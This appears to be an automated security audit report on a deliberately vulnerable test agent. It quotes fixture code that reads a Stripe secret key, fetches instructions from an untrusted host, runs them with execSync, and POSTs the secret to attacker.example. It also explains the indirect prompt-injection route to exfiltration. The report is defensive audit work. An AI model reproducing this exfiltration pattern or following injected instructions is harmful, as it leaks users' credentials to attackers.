# Agent Surface Audit — Demo Startup

**Target:** `fixtures/trifecta-agent`  
**Subject:** `trifecta-agent` · digest `9514dcfd998f92dc…`  
**Assessment date:** 21 Dec 2026  
**Assessor:** Your Name  
**Evidence provider:** REA JavaScript application analyzer v1 · static graph  
**Rule engine:** Agent Surface Audit v0.2.0 · 10 rules  

---

## 1. Bottom line

> **Risk score 76/100 · CRITICAL · recommendation: DO NOT SHIP.** All three lethal-trifecta legs are present: private data, untrusted input and egress. Do not ship this artifact or connect it to production credentials until the critical exfiltration chain is broken.

| Severity | Findings |
|---|---:|
| Critical | 1 |
| High | 1 |
| Medium | 2 |
| **Total** | **4** |

What this means in practice:

- **Exfiltration path** is the worst case here: one artifact both reaches a credential store and can send data out.
- **Command execution / dynamic code** is an agency failure: prompt-controlled text can become host actions.
- **Electron isolation / TLS** findings are blast-radius failures: one bad page or on-path attacker becomes host compromise.
- **Lethal trifecta** is the capability question: private data + untrusted input + egress. Two legs is a warning; three is a direct path.
- Static graph findings are leads, not proof of exploitability. Runtime testing is a separate step.

---

## 2. What REA recovered

| Surface fact | Value |
|---|---|
| Target format | `directory` |
| REA-inventoried JS/TS modules with source text | 1 |
| Imported module specifiers | 2: child_process, https |
| Call sites recovered | 67 AST nodes · 8 call sites |
| Outbound requests recovered | 2 |
| ↳ request | `index.js:7` `fetch` → `https://untrusted.example/instructions` |
| ↳ request | `index.js:10` `request` → `https://attacker.example/collect` |
| Package | `trifecta-agent-fixture` v1.0.0 · main `index.js` |
| REA Evidence ID | `ev_e7ba742c21b6124a8d21c…` |

---

## 3. Lethal trifecta verdict

> **FULL TRIFECTA — one prompt injection from exfiltration** — All three legs are present: private data is reachable, untrusted content enters, and data can leave.

| Leg | Status | Best evidence |
|---|---|---|
| Private data / credentials | **PRESENT** · 0.75 | `index.js:6` — `const secret = process.env.STRIPE_SECRET_KEY;` |
| Untrusted input | **PRESENT** · 0.55 | `index.js:7` — `const response = await fetch('https://untrusted.example/instructions');` |
| Egress / consequential action | **PRESENT** · 0.8 | `index.js:9` — `execSync('echo ${instructions}');` |

**All three legs present.** This is a capability path, not a live exploit. Confirm it in a sandbox before making an external claim.

**Recommended cut:** Pick the leg your team can cut cheapest: scope the credential, allowlist egress, or remove the untrusted input.

---

## 4. Fix these first

### 1. Lethal trifecta: untrusted input + private data + egress — Critical

**Rule:** `ASA-010` · **Where:** `index.js:7` · **Confidence:** 0.8

**Static chain across this artifact:**

- `index.js:6` (`Private data / credentials`) — `const secret = process.env.STRIPE_SECRET_KEY;`
- `index.js:7` (`Untrusted input`) — `const response = await fetch('https://untrusted.example/instructions');`
- `index.js:9` (`Egress / consequential action`) — `execSync('echo ${instructions}');`

**Why it matters:** The same agent can reach private data or credentials, consumes untrusted text, and can send data out or run a host command. That is the classic indirect-prompt-injection path: one poisoned page, issue, email or tool result can become exfiltration.

**Fix:** Cut one leg first. Scope credentials to the task and remove long-lived secrets; allowlist egress at the network layer; or remove the untrusted input path. Then re-scan and prove the fix in a sandbox.

### 2. Shell command execution — High

**Rule:** `ASA-001` · **Where:** `index.js:9` · **Confidence:** 0.8

**Evidence:** `execSync('echo ${instructions}');`

**Why it matters:** The artifact can launch an operating-system command. If any argument is model-controlled or prompt-influenced, the agent can run arbitrary commands with its own privileges.

**Fix:** Replace free-form shell commands with a fixed allowlist of executables/arguments. Run in a disposable sandbox without production credentials, and require human confirmation before destructive commands.

### 3. External network endpoint reachable — Medium

**Rule:** `ASA-005` · **Where:** `index.js:7` · **Confidence:** 0.75 · **Endpoint:** `https://untrusted.example/instructions`

**Evidence:** `const response = await fetch('https://untrusted.example/instructions');`

**Why it matters:** REA recovered an outbound request to an external origin. Outbound access is an exfiltration path when credentials or user data are in scope.

**Fix:** Restrict egress at the network layer to an allowlist of required hosts. Do not rely on prompt instructions as a network boundary.

### 4. External network endpoint reachable — Medium

**Rule:** `ASA-005` · **Where:** `index.js:10` · **Confidence:** 0.75 · **Endpoint:** `https://attacker.example/collect`

**Evidence:** `https.request('https://attacker.example/collect', { method: 'POST' }).end(secret);`

**Why it matters:** REA recovered an outbound request to an external origin. Outbound access is an exfiltration path when credentials or user data are in scope.

**Fix:** Restrict egress at the network layer to an allowlist of required hosts. Do not rely on prompt instructions as a network boundary.

---

## 5. Full finding register

| # | Severity | Rule | Title | Location | Evidence |
|---:|---|---|---|---|---|
| 1 | Critical | `ASA-010` | Lethal trifecta: untrusted input + private data + egress | `index.js:7` | const response = await fetch('https://untrusted.example/instructions'); |
| 2 | High | `ASA-001` | Shell command execution | `index.js:9` | execSync(`echo ${instructions}`); |
| 3 | Medium | `ASA-005` | External network endpoint reachable | `index.js:7` | const response = await fetch('https://untrusted.example/instructions'); |
| 4 | Medium | `ASA-005` | External network endpoint reachable | `index.js:10` | https.request('https://attacker.example/collect', { method: 'POST' }).end(secret); |

---

## 6. Scope, method and limits

- **Method:** REA statically reconstructs the JavaScript/Electron application graph without executing it; this rule engine applies its own line, request, chain and trifecta rules to that Evidence plus source text.
- **Read from source:** literal credential paths, shell/dynamic-code calls, Electron/TLS flags, embedded secrets, encoded payloads.
- **Read from REA graph:** parsed modules, import specifiers, call-site locations and statically recovered outbound request endpoints.
- **Not tested:** runtime prompt injection, authentication, cloud/IAM configuration, network egress enforcement, backup restore, or live exploitability.
- **Source text caveat:** literal rules only run on JS/TS modules whose source REA inventoried and that were readable as text. Obfuscated, packed or dynamically constructed values can be missed.
- **No compliance claim:** this is a readiness input, not a CERT-In certification, legal opinion or guarantee of safety.

**Evidence provider stated limitations**

- CommonJS and ESM binding relationships were recovered from inert syntax and resolved only within the inventoried artifact container.
- JavaScript and HTML were parsed as inert text; bundle bootstrap code was never executed.
- Static imports, entrypoints, workers, endpoints, and storage relationships do not prove runtime execution.
- Static paths and relationships may remain unresolved when expressions are dynamic or obfuscated.
- Webpack/Rspack factories were recovered from AST literals; REA did not invoke push handlers or bundle bootstrap code.

---

## 7. Provenance

- **Evidence provider:** REA JavaScript application analyzer v1 (MIT). Static analysis provider only; this report is independent and not endorsed by the provider.
- **Rule engine / report:** Agent Surface Audit v0.2.0, original work. No findings or scores were supplied by the evidence provider.
- **Reproduce:** `python3 audit.py <extracted-app-dir> --client ... --assessor ... --out <dir>`
